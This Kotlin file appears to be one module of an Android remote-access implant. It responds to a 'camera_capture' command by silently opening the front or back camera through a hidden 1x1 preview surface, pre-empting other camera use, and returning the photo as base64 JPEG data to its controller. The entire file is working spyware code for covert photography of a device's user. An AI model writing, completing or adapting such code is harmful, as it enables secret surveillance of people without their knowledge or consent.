package com.platform.agent.modules

import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.graphics.Matrix
import android.graphics.Rect
import android.graphics.SurfaceTexture
import android.graphics.YuvImage
import android.os.Handler
import android.os.Looper
import android.view.Surface
import androidx.camera.core.CameraSelector
import androidx.camera.core.CameraState
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.ImageProxy
import androidx.camera.core.Preview
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executor
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicReference

object CameraCaptureModule : ImplantModule {
    override val commandName = "camera_capture"

    /** Encoding off the main thread — full-res JPEG recompress can easily ANR main. */
    private val encodeExecutor = Executors.newSingleThreadExecutor { r ->
        Thread(r, "camera-capture-encode").apply { isDaemon = true }
    }

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireCamera(context)?.let { return it }
        val facing = params.optString("facing", "back").lowercase()
        val quality = params.optInt("quality", 80).coerceIn(20, 100)
        val timeoutMs = params.optLong("timeout_ms", 45_000L).coerceIn(10_000L, 90_000L)

        if (!CameraLock.acquireOrPreempt("capture", waitMs = 3000L, preemptStream = true)) {
            return JSONObject()
                .put("ok", false)
                .put("error", "camera_busy")
                .put("holder", CameraLock.currentHolder() ?: "unknown")
                .put("hint", "Camera is busy. Stop camera_stream / camera_video and retry.")
        }

        try {
            return doCapture(context, facing, quality, timeoutMs)
        } finally {
            CameraLock.release("capture")
        }
    }

    private fun doCapture(context: Context, facing: String, quality: Int, timeoutMs: Long): JSONObject {
        val latch = CountDownLatch(1)
        val resultRef = AtomicReference<JSONObject>(
            JSONObject().put("ok", false).put("error", "capture_timeout")
        )
        val firedRef = AtomicBoolean(false)

        val mainExecutor = ContextCompat.getMainExecutor(context)
        val handler = Handler(Looper.getMainLooper())

        mainExecutor.execute {
            try {
                val future = ProcessCameraProvider.getInstance(context)
                future.addListener({
                    var provider: ProcessCameraProvider? = null
                    var lifecycle: CaptureLifecycleOwner? = null
                    var preview: Preview? = null
                    var imageCapture: ImageCapture? = null

                    fun deliver(result: JSONObject) {
                        if (firedRef.compareAndSet(false, true)) {
                            resultRef.set(result)
                            try { preview?.setSurfaceProvider(null) } catch (_: Exception) {}
                            cleanup(provider, lifecycle)
                            latch.countDown()
                        }
                    }

                    val onJpeg: (ByteArray) -> Unit = { jpeg ->
                        deliver(
                            JSONObject()
                                .put("ok", true)
                                .put("facing", facing)
                                .put("bytes", jpeg.size)
                                .put("jpeg_b64", CryptoLayer.b64Encode(jpeg))
                                .put("mime_type", "image/jpeg")
                                .put("filename", "capture_${System.currentTimeMillis()}.jpg")
                        )
                    }
                    val onError: (String) -> Unit = { msg ->
                        deliver(JSONObject().put("ok", false).put("error", msg))
                    }

                    try {
                        provider = future.get()
                        lifecycle = CaptureLifecycleOwner().also { it.markResumed() }

                        val capture = ImageCapture.Builder()
                            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                            .build()
                        imageCapture = capture

                        // Tiny Preview surface — many OEM HALs need at least one
                        // preview stream bound or takePicture() never fires callbacks.
                        val p = Preview.Builder().build().also { pv ->
                            pv.setSurfaceProvider { request ->
                                val st = SurfaceTexture(0).apply { setDefaultBufferSize(1, 1) }
                                val surface = Surface(st)
                                request.provideSurface(surface, mainExecutor) {
                                    try { surface.release() } catch (_: Exception) {}
                                    try { st.release() } catch (_: Exception) {}
                                }
                            }
                        }
                        preview = p

                        val selector = if (facing == "front") {
                            CameraSelector.DEFAULT_FRONT_CAMERA
                        } else {
                            CameraSelector.DEFAULT_BACK_CAMERA
                        }

                        provider.unbindAll()
                        val camera = provider.bindToLifecycle(lifecycle, selector, p, capture)

                        // ROOT-CAUSE FIX: wait for CameraState.OPEN, don't guess a delay.
                        // If takePicture runs before OPEN, some OEMs drop the request
                        // silently — neither onCaptureSuccess nor onError ever fire,
                        // and the device appears to "keep trying" until our timeout.
                        val takeTriggered = AtomicBoolean(false)
                        val doTake = {
                            if (takeTriggered.compareAndSet(false, true)) {
                                handler.postDelayed({
                                    triggerCapture(capture, quality, mainExecutor, onJpeg, onError)
                                }, 150L)
                            }
                        }

                        camera.cameraInfo.cameraState.observe(lifecycle) { state ->
                            when (state?.type) {
                                CameraState.Type.OPEN -> doTake()
                                CameraState.Type.CLOSED -> {
                                    val err = state.error
                                    if (err != null) {
                                        Logx.e(
                                            "CameraCaptureModule",
                                            "camera CLOSED before capture: code=${err.code} msg=${err.cause?.message}"
                                        )
                                        onError("camera_closed_${err.code}")
                                    }
                                }
                                else -> {}
                            }
                        }

                        // Safety net — if OPEN never arrives, attempt anyway so the
                        // caller gets a real error rather than a silent hang.
                        handler.postDelayed({
                            if (!takeTriggered.get()) {
                                Logx.w(
                                    "CameraCaptureModule",
                                    "CameraState never reached OPEN within 3.5s; attempting capture anyway"
                                )
                                doTake()
                            }
                        }, 3500L)

                    } catch (ex: Exception) {
                        Logx.e("CameraCaptureModule", "camera init failed", ex)
                        onError(ex.message ?: "camera_init_failed")
                    }
                }, mainExecutor)
            } catch (ex: Exception) {
                resultRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "executor_error"))
                latch.countDown()
            }
        }

        val finished = latch.await(timeoutMs, TimeUnit.MILLISECONDS)
        if (!finished) {
            Logx.w("CameraCaptureModule", "capture timed out after ${timeoutMs}ms")
            // Synchronously unbind before we return / release the lock so the next
            // call doesn't race with a stale bind. Without this, retries stack up
            // and the camera appears to keep firing on the device.
            val unbindLatch = CountDownLatch(1)
            try {
                mainExecutor.execute {
                    try { ProcessCameraProvider.getInstance(context).get().unbindAll() }
                    catch (_: Exception) {}
                    finally { unbindLatch.countDown() }
                }
                unbindLatch.await(1500, TimeUnit.MILLISECONDS)
            } catch (_: Exception) {}
        }
        return resultRef.get()
    }

    private fun triggerCapture(
        imageCapture: ImageCapture,
        quality: Int,
        mainExecutor: Executor,
        onJpeg: (ByteArray) -> Unit,
        onError: (String) -> Unit,
    ) {
        try {
            imageCapture.takePicture(mainExecutor, object : ImageCapture.OnImageCapturedCallback() {
                override fun onCaptureSuccess(image: ImageProxy) {
                    encodeExecutor.execute {
                        try {
                            val jpeg = imageProxyToJpeg(image, quality)
                            onJpeg(jpeg)
                        } catch (ex: Exception) {
                            onError(ex.message ?: "encode_error")
                        } finally {
                            try { image.close() } catch (_: Exception) {}
                        }
                    }
                }

                override fun onError(exception: ImageCaptureException) {
                    onError(exception.message ?: "capture_failed")
                }
            })
        } catch (ex: Exception) {
            onError(ex.message ?: "take_picture_failed")
        }
    }

    private fun cleanup(provider: ProcessCameraProvider?, lifecycle: CaptureLifecycleOwner?) {
        try { provider?.unbindAll() } catch (_: Exception) {}
        try { lifecycle?.markDestroyed() } catch (_: Exception) {}
    }

    private fun imageProxyToJpeg(image: ImageProxy, quality: Int): ByteArray {
        val rawJpeg = if (image.format == ImageFormat.JPEG) {
            val buf = image.planes[0].buffer
            val bytes = ByteArray(buf.remaining())
            buf.get(bytes)
            val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
            if (bmp != null) {
                val out = ByteArrayOutputStream()
                bmp.compress(Bitmap.CompressFormat.JPEG, quality, out)
                bmp.recycle()
                out.toByteArray()
            } else {
                bytes
            }
        } else {
            val yBuffer = image.planes[0].buffer
            val uBuffer = image.planes[1].buffer
            val vBuffer = image.planes[2].buffer
            val ySize = yBuffer.remaining()
            val uSize = uBuffer.remaining()
            val vSize = vBuffer.remaining()
            val nv21 = ByteArray(ySize + uSize + vSize)
            yBuffer.get(nv21, 0, ySize)
            vBuffer.get(nv21, ySize, vSize)
            uBuffer.get(nv21, ySize + vSize, uSize)
            val yuv = YuvImage(nv21, ImageFormat.NV21, image.width, image.height, null)
            val out = ByteArrayOutputStream()
            yuv.compressToJpeg(Rect(0, 0, image.width, image.height), quality, out)
            out.toByteArray()
        }
        return rotateJpeg(rawJpeg, image.imageInfo.rotationDegrees, quality)
    }

    private fun rotateJpeg(jpeg: ByteArray, degrees: Int, quality: Int): ByteArray {
        if (degrees == 0) return jpeg
        val src = BitmapFactory.decodeByteArray(jpeg, 0, jpeg.size) ?: return jpeg
        val matrix = Matrix().apply { postRotate(degrees.toFloat()) }
        val rotated = Bitmap.createBitmap(src, 0, 0, src.width, src.height, matrix, true)
        src.recycle()
        val out = ByteArrayOutputStream()
        rotated.compress(Bitmap.CompressFormat.JPEG, quality, out)
        rotated.recycle()
        return out.toByteArray()
    }

    private class CaptureLifecycleOwner : LifecycleOwner {
        private val registry = LifecycleRegistry(this)
        override val lifecycle: Lifecycle get() = registry
        fun markResumed() { registry.currentState = Lifecycle.State.RESUMED }
        fun markDestroyed() { registry.currentState = Lifecycle.State.DESTROYED }
    }
}
